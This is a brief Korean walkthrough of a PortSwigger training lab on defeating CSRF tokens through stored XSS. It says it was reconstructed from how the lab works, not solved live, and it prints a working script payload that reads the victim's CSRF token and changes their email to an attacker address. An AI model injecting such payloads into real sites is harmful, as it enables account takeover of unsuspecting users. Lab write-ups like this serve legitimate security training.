# XSS로 CSRF 방어 우회하기

- 원문: [Lab](https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-perform-csrf)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

Stored XSS로 CSRF 토큰을 읽어 피해자의 이메일을 변경.

## 풀이

스크립트가 account 페이지를 fetch → 토큰 파싱 → 변경 요청 전송.

```
<script>
fetch('/my-account').then(r=>r.text()).then(t=>{
  var tok=t.match(/name="csrf" value="([^"]+)"/)[1];
  fetch('/my-account/change-email',{method:'POST',body:'email=a@evil.com&csrf='+tok});
});
</script>
```

## 포인트

- XSS가 있으면 CSRF 토큰 방어는 무력화된다.
